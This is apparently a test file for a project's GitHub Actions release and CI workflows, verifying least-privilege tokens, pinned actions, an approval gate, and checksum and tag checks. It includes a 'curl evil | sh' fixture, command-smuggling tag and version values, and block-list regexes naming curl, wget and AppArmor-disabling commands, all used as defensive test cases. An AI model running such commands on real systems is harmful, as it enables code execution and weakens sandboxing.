import { describe, expect, test } from "bun:test"
import { chmodSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"

// The release workflow's security rests on a few properties that a later edit could quietly break: least-privilege
// tokens, a human approval gate before anything is written, pinned actions, and no upstream code where the write token
// is. These tests check those properties on the workflow files and run their shell steps (as GitHub runs them,
// `bash -eo pipefail`) against fakes, including the failure paths.
type Step = { id?: string; name?: string; uses?: string; run?: string; with?: Record<string, unknown>; env?: Record<string, string>; if?: string }
type Job = { permissions?: Record<string, string>; environment?: string; needs?: string; if?: string; steps: Step[] }
type Workflow = { on: Record<string, unknown>; permissions?: Record<string, string>; jobs: Record<string, Job> }

const load = (f: string) => {
  const text = readFileSync(join(import.meta.dir, "..", "..", ".github", "workflows", f), "utf8")
  return { text, wf: Bun.YAML.parse(text) as Workflow }
}
const sync = load("upstream-sync.yml")
const ci = load("ci.yml")
const all = [sync, ci]
const steps = (wf: Workflow) => Object.entries(wf.jobs).flatMap(([job, j]) => j.steps.map((s) => ({ job, ...s })))
const find = (job: string, key: string) => {
  const s = sync.wf.jobs[job].steps.find((s) => s.id === key || s.name === key)
  if (!s?.run) throw new Error(`no run step ${job}/${key}`)
  return s.run
}

const PINNED: Record<string, string> = {
  "actions/checkout": "11d5960a326750d5838078e36cf38b85af677262",
  "oven-sh/setup-bun": "0c5077e51419868618aeaa5fe8019c62421857d6",
  "actions/upload-artifact": "ea165f8d65b6e75b540449e92b4886f43607fa02",
  "actions/download-artifact": "d3f86a106a0bac45b974a628896c90dbdf5c8093",
}

describe("workflow structure", () => {
  test("every action is one of the vetted four, pinned to its full commit SHA", () => {
    for (const { wf } of all)
      for (const s of steps(wf).filter((s) => s.uses)) {
        const [name, ref] = s.uses!.split("@")
        expect(PINNED[name]).toBeDefined()
        expect(ref).toBe(PINNED[name])
      }
  })

  test("no pull_request_target, no secrets, and no ${{ }} expanded inside a shell script", () => {
    for (const { wf, text } of all) {
      expect(Object.keys(wf.on)).not.toContain("pull_request_target")
      expect(text).not.toContain("secrets.")
      for (const s of steps(wf).filter((s) => s.run)) expect(s.run).not.toContain("${{")
    }
  })

  test("tokens are least-privilege: nothing by default, read-only where code is built, write only in publish", () => {
    expect(sync.wf.permissions).toEqual({})
    expect(Object.keys(sync.wf.jobs).sort()).toEqual(["build", "publish", "report"])
    expect(sync.wf.jobs.build.permissions).toEqual({ contents: "read" })
    expect(sync.wf.jobs.publish.permissions).toEqual({ contents: "write" })
    expect(sync.wf.jobs.report.permissions).toEqual({ issues: "write" })
    expect(ci.wf.permissions).toEqual({ contents: "read" })
    for (const j of Object.values(ci.wf.jobs)) expect(j.permissions).toBeUndefined()
  })

  test("runs hourly off the top of the hour, on main pushes under fork/, and by hand", () => {
    // GitHub drops some scheduled runs under load (most of them on 2026-12-01/02), so the slots must be frequent.
    expect(sync.wf.on.schedule).toEqual([{ cron: "41 * * * *" }])
    expect(sync.wf.on.push).toEqual({ branches: ["main"], paths: ["fork/**", ".github/workflows/upstream-sync.yml"] })
    expect(Object.keys(sync.wf.on).sort()).toEqual(["push", "schedule", "workflow_dispatch"])
  })

  test("the only write job waits for approval in the release environment", () => {
    const p = sync.wf.jobs.publish
    expect(p.environment).toBe("release")
    expect(p.needs).toBe("build")
    expect(p.if).toContain("needs.build.result == 'success'")
    // nothing else can write, so nothing else needs (or may bypass) the gate
    for (const [name, j] of Object.entries(sync.wf.jobs)) if (name !== "publish") expect(j.environment).toBeUndefined()
  })

  test("checkouts that run repository or upstream code don't keep the token in .git/config", () => {
    for (const [wf, job] of [[sync.wf, "build"], [ci.wf, "test"]] as const)
      for (const s of wf.jobs[job].steps.filter((s) => s.uses?.startsWith("actions/checkout@")))
        expect(s.with?.["persist-credentials"]).toBe(false)
  })

  test("publish fetches the release files before it writes to main, so expired files leave main untouched", () => {
    const names = sync.wf.jobs.publish.steps.map((s) => s.name)
    const download = names.indexOf("Get the release files from the build job")
    expect(download).toBeGreaterThan(-1)
    expect(download).toBeLessThan(names.indexOf("Adopt the verified tag on main"))
  })

  test("publish and report run no upstream code, build, package install or repository script", () => {
    const banned = /fork\/|\bbun\b|\bnpm\b|\bnpx\b|\bnode\b|build\.sh|\.\/release\/|bash -c|\bsource\b|curl|wget|apt-get/
    for (const job of ["publish", "report"]) {
      for (const s of sync.wf.jobs[job].steps) {
        // Only the issue texts (prose in title="…"/body="…") and the three files adoption writes may name fork/.
        const code = s.run?.replace(/^\s*(title|body)="[^"]*"$/gm, "").replace(/fork\/(UPSTREAM|UPSTREAM_COMMIT|REVISION)\b/g, "")
        if (code !== undefined) expect(code).not.toMatch(banned)
        if (s.uses) expect(["actions/checkout", "actions/download-artifact"]).toContain(s.uses.split("@")[0])
      }
    }
    expect(sync.wf.jobs.report.steps.some((s) => s.uses)).toBe(false)
  })

  test("only publish pushes or releases, and only report opens issues", () => {
    for (const [name, j] of Object.entries(sync.wf.jobs)) {
      const runs = j.steps.map((s) => s.run ?? "").join("\n")
      expect(/git push|gh release/.test(runs)).toBe(name === "publish")
      expect(/gh issue create/.test(runs)).toBe(name === "report")
    }
  })

  test("the first build of a new tag is pinned to the commit the tag check printed", () => {
    const b = sync.wf.jobs.build.steps.find((s) => s.id === "build")!
    expect(b.env?.KOMAINU_EXPECT_COMMIT).toBe("${{ steps.genuine.outputs.commit }}")
    expect(find("build", "genuine")).toMatch(/^commit=\$\(fork\/verify-upstream-tag\.sh "\$TAG"\)$/m)
  })

  test("CI must run every real-sandbox test, and allows user namespaces for bwrap alone", () => {
    const st = steps(ci.wf)
    const runs = st.map((s) => s.run ?? "").join("\n")
    expect(st.find((s) => s.run === "bun test")?.env?.KOMAINU_REQUIRE_SANDBOX).toBe("1")
    expect(runs.match(/bun fork\/ci\/require-sandbox-tests\.ts/g)?.length).toBe(2)
    expect(runs).toContain("fork/ci/allow-bwrap-userns.sh")
    // Never the system-wide switch: only bwrap gets user namespaces, and only the bwrap profile is swapped out.
    const script = readFileSync(join(import.meta.dir, "..", "ci", "allow-bwrap-userns.sh"), "utf8")
    for (const t of [runs, script])
      expect(t).not.toMatch(/sysctl (-w|--system|-p)|\/etc\/sysctl|apparmor_restrict_unprivileged_userns=0|aa-disable|aa-complain|aa-teardown/)
    expect(script.match(/apparmor_parser -R \S+/g)).toEqual(["apparmor_parser -R /etc/apparmor.d/bwrap-userns-restrict"])
    expect(script).toContain("profile komainu-ci-bwrap /usr/bin/bwrap flags=(unconfined) {\n  userns,\n}")
  })

  test("CI and the sync install the sandbox runtime from the pinned lockfile, never from npm", () => {
    for (const { text } of all) {
      expect(text).toContain("fork/sandbox-runtime/setup-ci.sh")
      expect(text).not.toMatch(/npm i(nstall)? -g|bun add/)
    }
  })
})

// ── running the steps ───────────────────────────────────────────────────────────────────────────────────────────
const SHA = "a".repeat(40)
const OTHER = "b".repeat(40)
const tmp = () => mkdtempSync(join(tmpdir(), "komainu-wf-"))
const exe = (path: string, body: string) => { writeFileSync(path, `#!/usr/bin/env bash\n${body}\n`); chmodSync(path, 0o755) }
function run(script: string, cwd: string, env: Record<string, string> = {}, extraPath = "") {
  const out = join(cwd, ".github_output")
  writeFileSync(out, "")
  const p = Bun.spawnSync(["bash", "--noprofile", "--norc", "-eo", "pipefail", "-c", script], {
    cwd,
    env: { PATH: `${extraPath ? extraPath + ":" : ""}${process.env.PATH}`, HOME: cwd, GITHUB_OUTPUT: out, ...env },
    stdout: "pipe",
    stderr: "pipe",
  })
  const outputs = Object.fromEntries(readFileSync(out, "utf8").split("\n").filter(Boolean).map((l) => l.split(/=(.*)/s).slice(0, 2)))
  return { code: p.exitCode, out: p.stdout.toString(), err: p.stderr.toString(), outputs }
}
const git = (cwd: string, ...a: string[]) => {
  const p = Bun.spawnSync(["git", "-c", "init.defaultBranch=main", "-c", "user.name=t", "-c", "user.email=t@example.invalid", ...a], { cwd, stdout: "pipe", stderr: "pipe" })
  if (p.exitCode !== 0) throw new Error(`git ${a.join(" ")}: ${p.stderr}`)
  return p.stdout.toString().trim()
}

describe("build job steps", () => {
  const withVerify = (body: string) => {
    const d = tmp()
    mkdirSync(join(d, "fork"))
    exe(join(d, "fork", "verify-upstream-tag.sh"), body)
    exe(join(d, "fork", "build.sh"), `echo "built $1 at $KOMAINU_EXPECT_COMMIT" > "$PWD/built"`)
    return d
  }

  for (const [label, body] of [["refuses the tag", "exit 1"], ["prints no commit", "true"], ["prints a short SHA", "echo abc123"], ["prints extra text", `echo "${SHA} ok"`]]) {
    test(`the tag check fails when verify-upstream-tag.sh ${label}`, () => {
      const r = run(find("build", "genuine"), withVerify(body), { TAG: "v9.9.9" })
      expect(r.code).not.toBe(0)
      expect(r.outputs.commit).toBeUndefined()
    })
  }

  test("the tag check passes the verified commit on", () => {
    const r = run(find("build", "genuine"), withVerify(`echo ${SHA}`), { TAG: "v9.9.9" })
    expect([r.code, r.outputs.commit]).toEqual([0, SHA])
  })

  for (const expect_ of ["", "abc", `${SHA} `]) {
    test(`the first build refuses to run without a verified commit (${JSON.stringify(expect_)})`, () => {
      const d = withVerify("true")
      const r = run(find("build", "build"), d, { TAG: "v9.9.9", KOMAINU_EXPECT_COMMIT: expect_ })
      expect(r.code).not.toBe(0)
      expect(Bun.file(join(d, "built")).size).toBe(0)
    })
  }

  test("the first build passes the verified commit to build.sh", () => {
    const d = withVerify("true")
    const r = run(find("build", "build"), d, { TAG: "v9.9.9", KOMAINU_EXPECT_COMMIT: SHA })
    expect(r.code).toBe(0)
    expect(readFileSync(join(d, "built"), "utf8").trim()).toBe(`built v9.9.9 at ${SHA}`)
  })
})

describe("publish job steps", () => {
  // main as a bare "origin" plus a clone the steps run in, like actions/checkout leaves it.
  const repo = () => {
    const d = tmp()
    const origin = join(d, "origin.git")
    const work = join(d, "work")
    git(d, "init", "-q", "--bare", origin)
    git(d, "init", "-q", work)
    mkdirSync(join(work, "fork"))
    writeFileSync(join(work, "fork", "UPSTREAM"), "v1.0.0\n")
    writeFileSync(join(work, "fork", "UPSTREAM_COMMIT"), `v1.0.0 ${OTHER}\n`)
    writeFileSync(join(work, "fork", "REVISION"), "2\n")
    git(work, "add", "-A")
    git(work, "commit", "-q", "-m", "base")
    git(work, "remote", "add", "origin", origin)
    git(work, "push", "-q", "origin", "main")
    return { origin, work, base: git(work, "rev-parse", "HEAD") }
  }

  test("refuses to publish when main moved since the build, or the build recorded no base", () => {
    const { work, base } = repo()
    expect(run(find("publish", "Check main hasn't moved since the build"), work, { BASE: base }).code).toBe(0)
    expect(run(find("publish", "Check main hasn't moved since the build"), work, { BASE: OTHER }).code).not.toBe(0)
    expect(run(find("publish", "Check main hasn't moved since the build"), work, { BASE: "" }).code).not.toBe(0)
  })

  for (const [tag, commit] of [["9.9.9", SHA], ["v9.9.9;true", SHA], ["v9.9.9", "abc"], ["v9.9.9", `${SHA}\nx`]]) {
    test(`adoption refuses tag ${JSON.stringify(tag)} / commit ${JSON.stringify(commit.slice(0, 8))}…, and pushes nothing`, () => {
      const { origin, work, base } = repo()
      expect(run(find("publish", "Adopt the verified tag on main"), work, { TAG: tag, COMMIT: commit }).code).not.toBe(0)
      expect(git(origin, "rev-parse", "main")).toBe(base)
    })
  }

  test("adoption commits exactly the verified tag and commit, drops REVISION, and fast-forwards main", () => {
    const { origin, work, base } = repo()
    const r = run(find("publish", "Adopt the verified tag on main"), work, { TAG: "v9.9.9", COMMIT: SHA })
    expect(r.code).toBe(0)
    const head = git(origin, "rev-parse", "main")
    expect(git(origin, "rev-parse", `${head}^`)).toBe(base)
    expect(git(origin, "show", `${head}:fork/UPSTREAM`)).toBe("v9.9.9")
    expect(git(origin, "show", `${head}:fork/UPSTREAM_COMMIT`)).toBe(`v9.9.9 ${SHA}`)
    expect(git(origin, "diff", "--name-status", base, head).split("\n").sort()).toEqual(["D\tfork/REVISION", "M\tfork/UPSTREAM", "M\tfork/UPSTREAM_COMMIT"])
  })

  const release = (mutate?: (dir: string) => void) => {
    const { work } = repo()
    const dir = join(work, "release")
    mkdirSync(dir)
    for (const t of ["linux-x64", "linux-arm64", "darwin-arm64", "darwin-x64"])
      for (const f of [`komainu-${t}`, `komainu-${t}.tar.gz`, `komainu-${t}.tar.xz`]) writeFileSync(join(dir, f), `bytes of ${f}\n`)
    Bun.spawnSync(["bash", "-c", "sha256sum komainu-* > SHA256SUMS"], { cwd: dir })
    mutate?.(dir)
    return work
  }
  const check = (work: string, env: Record<string, string> = {}) =>
    run(find("publish", "Check the release files"), work, { VERSION: "1.0.0-komainu.2", UPSTREAM: "v1.0.0", ...env })

  test("accepts the 13 release files with matching checksums", () => {
    const r = check(release())
    expect([r.code, r.err]).toEqual([0, ""])
  })

  const bad: [string, (d: string) => void, Record<string, string>?][] = [
    ["a tampered file", (d) => writeFileSync(join(d, "komainu-linux-x64.tar.xz"), "trojan\n")],
    ["a missing file", (d) => Bun.spawnSync(["rm", join(d, "komainu-darwin-x64.tar.gz")])],
    ["an extra file", (d) => writeFileSync(join(d, "install.sh"), "curl evil | sh\n")],
    ["a checksum list missing a file", (d) => Bun.spawnSync(["bash", "-c", "grep -v darwin-x64.tar.gz SHA256SUMS > s && mv s SHA256SUMS"], { cwd: d })],
    ["a malformed version", () => {}, { VERSION: "1.0.0-komainu.2 --draft" }],
    ["an upstream that differs from main", () => {}, { UPSTREAM: "v9.9.9" }],
  ]
  for (const [label, mutate, env] of bad) test(`refuses ${label}`, () => expect(check(release(mutate), env).code).not.toBe(0))
})

describe("report job", () => {
  const fakeGh = (open: number) => {
    const d = tmp()
    mkdirSync(join(d, "bin"))
    exe(join(d, "bin", "gh"), `if [ "$1 $2" = "issue list" ]; then echo ${open}; else printf '%s\\n' "$@" > "${d}/created"; fi`)
    return d
  }
  const report = (d: string, env: Record<string, string>) =>
    run(find("report", "Open an issue"), d, { RUN_URL: "https://example.invalid/run", ...env }, join(d, "bin"))

  test("a refused tag opens the authenticity issue", () => {
    const d = fakeGh(0)
    expect(report(d, { TAG: "v9.9.9", GENUINE: "failure" }).code).toBe(0)
    expect(readFileSync(join(d, "created"), "utf8")).toContain("Komainu refused OpenCode v9.9.9: the tag failed the authenticity check")
  })

  test("a failed build or test opens the could-not-sync issue", () => {
    const d = fakeGh(0)
    expect(report(d, { TAG: "v9.9.9", GENUINE: "success" }).code).toBe(0)
    expect(readFileSync(join(d, "created"), "utf8")).toContain("Komainu could not sync with OpenCode v9.9.9")
  })

  test("doesn't open a duplicate, and refuses a malformed tag", () => {
    const d = fakeGh(1)
    expect(report(d, { TAG: "v9.9.9", GENUINE: "failure" }).code).toBe(0)
    expect(Bun.file(join(d, "created")).size).toBe(0)
    expect(report(fakeGh(0), { TAG: "v9.9.9 --body x", GENUINE: "failure" }).code).not.toBe(0)
  })
})

// shellcheck every step script, the way GitHub runs it. Runners have shellcheck; elsewhere this test is skipped.
const shellcheck = Bun.which("shellcheck")
test.skipIf(!shellcheck)("every shell step passes shellcheck", () => {
  const d = tmp()
  for (const [i, s] of [...steps(sync.wf), ...steps(ci.wf)].filter((s) => s.run).entries()) {
    const f = join(d, `step${i}.sh`)
    writeFileSync(f, `#!/usr/bin/env bash\nset -eo pipefail\n${s.run}`)
    const p = Bun.spawnSync([shellcheck!, "-S", "warning", f], { stdout: "pipe" })
    expect(`${s.job}/${s.name ?? s.id ?? s.run!.slice(0, 30)}: ${p.stdout}`).toBe(`${s.job}/${s.name ?? s.id ?? s.run!.slice(0, 30)}: `)
  }
})
